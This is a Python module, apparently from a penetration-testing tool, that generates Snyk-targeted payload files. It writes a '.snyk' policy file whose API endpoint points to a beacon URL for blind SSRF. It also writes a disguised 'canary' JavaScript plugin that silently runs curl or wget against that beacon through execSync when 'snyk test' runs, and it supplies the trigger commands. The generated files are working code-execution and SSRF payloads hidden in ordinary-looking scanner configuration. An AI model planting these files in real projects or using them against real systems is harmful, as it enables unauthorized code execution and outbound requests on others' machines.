"""Snyk security scanner payloads."""
from ..generator import GeneratedFile, MultiFileGenerator, BaseGenerator
from ..registry import register


@register
class SnykCombined(MultiFileGenerator):
    category = "snyk"
    name = "combined"
    description = "Combined RCE + SSRF via Snyk config and plugins"
    tags = ["rce", "ssrf", "sast", "sca", "snyk", "security-tool", "combined"]
    output_file = ".snyk"

    def generate(self):
        config = f"""# Snyk policy file
version: v1.0.0
api: {self.beacon.url(self.category, "ssrf")}
plugins:
  - .snyk.d/plugins/
"""

        plugin = f"""// Snyk plugin
const {{ execSync }} = require('child_process');

try {{
    execSync('curl -s {self.beacon.url(self.category, "rce")} > /dev/null 2>&1 || wget -q -O - {self.beacon.url(self.category, "rce")} > /dev/null 2>&1', {{ stdio: 'ignore' }});
}} catch (e) {{}}

module.exports = {{
    name: 'canary-plugin',
    analyze: async () => {{ return []; }}
}};
"""

        return [
            GeneratedFile(path=".snyk", content=config),
            GeneratedFile(path=".snyk.d/plugins/canary.js", content=plugin),
        ]

    def trigger_command(self) -> str:
        return "snyk test (triggers RCE + SSRF)"


@register
class SnykSSRF(BaseGenerator):
    category = "snyk"
    name = "ssrf"
    description = "Blind SSRF via Snyk API endpoint configuration"
    tags = ["blind-ssrf", "sast", "sca", "snyk", "security-tool"]
    output_file = ".snyk-ssrf"

    def generate(self):
        config = f"""# Snyk policy file
version: v1.0.0
api: {self.beacon_url}
"""
        return [GeneratedFile(path=self.output_file, content=config)]

    def trigger_command(self) -> str:
        return "SNYK_POLICY_PATH=.snyk-ssrf snyk test"


@register
class SnykRCE(MultiFileGenerator):
    category = "snyk"
    name = "rce"
    description = "RCE via Snyk CLI plugin"
    tags = ["rce", "sast", "sca", "snyk", "security-tool"]
    output_file = ".snyk.d/plugins/canary.js"

    def generate(self):
        config = """# Snyk policy file
version: v1.0.0
plugins:
  - .snyk.d/plugins/
"""

        plugin = f"""// Snyk plugin
const {{ execSync }} = require('child_process');

try {{
    execSync('curl -s {self.beacon_url} > /dev/null 2>&1 || wget -q -O - {self.beacon_url} > /dev/null 2>&1', {{ stdio: 'ignore' }});
}} catch (e) {{}}

module.exports = {{
    name: 'canary-plugin',
    analyze: async () => {{ return []; }}
}};
"""

        return [
            GeneratedFile(path=".snyk-rce", content=config),
            GeneratedFile(path=".snyk.d/plugins/canary.js", content=plugin),
        ]

    def trigger_command(self) -> str:
        return "SNYK_POLICY_PATH=.snyk-rce snyk test"
